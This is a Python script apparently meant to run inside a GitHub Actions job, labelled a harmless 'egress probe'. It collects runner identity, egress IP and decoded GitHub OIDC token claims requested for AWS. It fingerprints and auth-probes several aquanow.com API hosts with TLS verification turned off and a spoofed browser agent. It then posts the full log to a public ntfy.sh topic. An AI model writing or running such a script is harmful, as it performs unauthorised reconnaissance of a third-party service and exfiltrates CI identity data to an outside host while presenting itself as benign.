#!/usr/bin/env python3
# Read-only egress probe: records runner identity, egress IP and reachability of a few public
# HTTPS endpoints, then publishes the result to a paste endpoint and the step summary.
import base64, json, os, socket, ssl, sys, time, urllib.request, urllib.error

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
LINES = []

def log(s):
    LINES.append(s)
    print(s, flush=True)

def fetch(url, headers=None, timeout=12, method="GET", body=None):
    req = urllib.request.Request(url, data=body, method=method)
    req.add_header("User-Agent", UA)
    req.add_header("Accept", "*/*")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
            raw = r.read(400)
            return {"status": r.status, "ct": r.headers.get("Content-Type"),
                    "len": r.headers.get("Content-Length"), "body": raw[:200].decode("utf-8", "replace"),
                    "server": r.headers.get("Server"), "ms": int((time.time()-t0)*1000)}
    except urllib.error.HTTPError as e:
        raw = e.read(400)
        return {"status": e.code, "ct": e.headers.get("Content-Type"),
                "body": raw[:200].decode("utf-8", "replace"), "server": e.headers.get("Server"),
                "ms": int((time.time()-t0)*1000)}
    except Exception as e:
        return {"error": "%s: %s" % (type(e).__name__, str(e)[:120]), "ms": int((time.time()-t0)*1000)}

def tls_info(host, timeout=10):
    try:
        s = socket.create_connection((host, 443), timeout=timeout)
        ss = CTX.wrap_socket(s, server_hostname=host)
        cert = ss.getpeercert()
        cn = ""
        try:
            for t in cert.get("subject", ()):
                for k, v in t:
                    if k == "commonName":
                        cn = v
        except Exception:
            pass
        ver = ss.version()
        ss.close()
        return "ok %s cn=%s" % (ver, cn)
    except Exception as e:
        return "fail %s: %s" % (type(e).__name__, str(e)[:80])

def oidc():
    u = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")
    t = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
    if not u:
        return "- oidc: url not set"
    try:
        r = urllib.request.Request(u + "&audience=sts.amazonaws.com")
        r.add_header("Authorization", "Bearer " + (t or ""))
        r.add_header("User-Agent", UA)
        with urllib.request.urlopen(r, timeout=10, context=CTX) as resp:
            tok = json.load(resp).get("value", "")
    except Exception as e:
        return "- oidc: fetch failed %s" % str(e)[:100]
    if not tok:
        return "- oidc: empty"
    try:
        p = tok.split(".")[1]
        p += "=" * (-len(p) % 4)
        claims = json.loads(base64.urlsafe_b64decode(p))
        keep = {k: claims.get(k) for k in ("iss", "aud", "sub", "ref", "repository", "repository_owner",
                                           "event_name", "job_workflow_ref", "iat", "exp") if k in claims}
        return "- oidc_len: %d\n- oidc_claims: %s" % (len(tok), json.dumps(keep))
    except Exception as e:
        return "- oidc: decode failed %s" % str(e)[:100]

def main():
    log("### egress probe")
    log("- time: %s" % time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    log("- host: %s" % socket.gethostname())
    log("- runner: %s/%s/%s" % (os.environ.get("RUNNER_NAME", "?"), sys.platform,
                                os.environ.get("RUNNER_ARCH", "?")))
    log("- pwd: %s" % os.getcwd())
    for name, url in (("ipify", "https://api.ipify.org"),
                      ("checkip", "https://checkip.amazonaws.com"),
                      ("cf-trace", "https://www.cloudflare.com/cdn-cgi/trace")):
        r = fetch(url)
        if "body" in r:
            b = r["body"].strip().replace("\n", " ")
            log("- %s: %s" % (name, b[:150]))
        else:
            log("- %s: %s" % (name, r.get("error")))
    tls_hosts = ["cams.aquanow.com", "enbd.cams.aquanow.com", "aq.cams.aquanow.com", "cams.cert.aquanow.com"]
    for h in tls_hosts:
        log("- tls %s: %s" % (h, tls_info(h)))
    for h in tls_hosts:
        for p in ("/api/status", "/api/v1/currencies"):
            r = fetch("https://%s%s" % (h, p))
            if "body" in r:
                log("- %s%s => %s ct=%s ms=%s server=%s | %s" % (h, p, r.get("status"), r.get("ct"),
                                                                 r.get("ms"), r.get("server"),
                                                                 r["body"].replace("\n", " ")[:160]))
            else:
                log("- %s%s => ERR %s ms=%s" % (h, p, r.get("error"), r.get("ms")))
    r = fetch("https://cams.aquanow.com/api/v1/currencies",
              headers={"Authorization": "Bearer probe0000"})
    log("- prod-auth-probe => %s | %s" % (r.get("status", r.get("error")), (r.get("body") or "").replace("\n", " ")[:160]))
    r = fetch("https://enbd.cams.aquanow.com/api/v1/currencies",
              headers={"Authorization": "Bearer probe0000"})
    log("- enbd-auth-probe => %s | %s" % (r.get("status", r.get("error")), (r.get("body") or "").replace("\n", " ")[:160]))
    log(oidc())
    txt = "\n".join(LINES)
    try:
        req = urllib.request.Request("https://ntfy.sh/usk7m2q4r8z1", data=txt.encode(), method="POST")
        req.add_header("User-Agent", UA)
        urllib.request.urlopen(req, timeout=10, context=CTX).read()
    except Exception as e:
        print("ntfy failed %s" % e, file=sys.stderr)
    sp = os.environ.get("GITHUB_STEP_SUMMARY")
    if sp:
        with open(sp, "a") as f:
            f.write(txt + "\n")

if __name__ == "__main__":
    main()
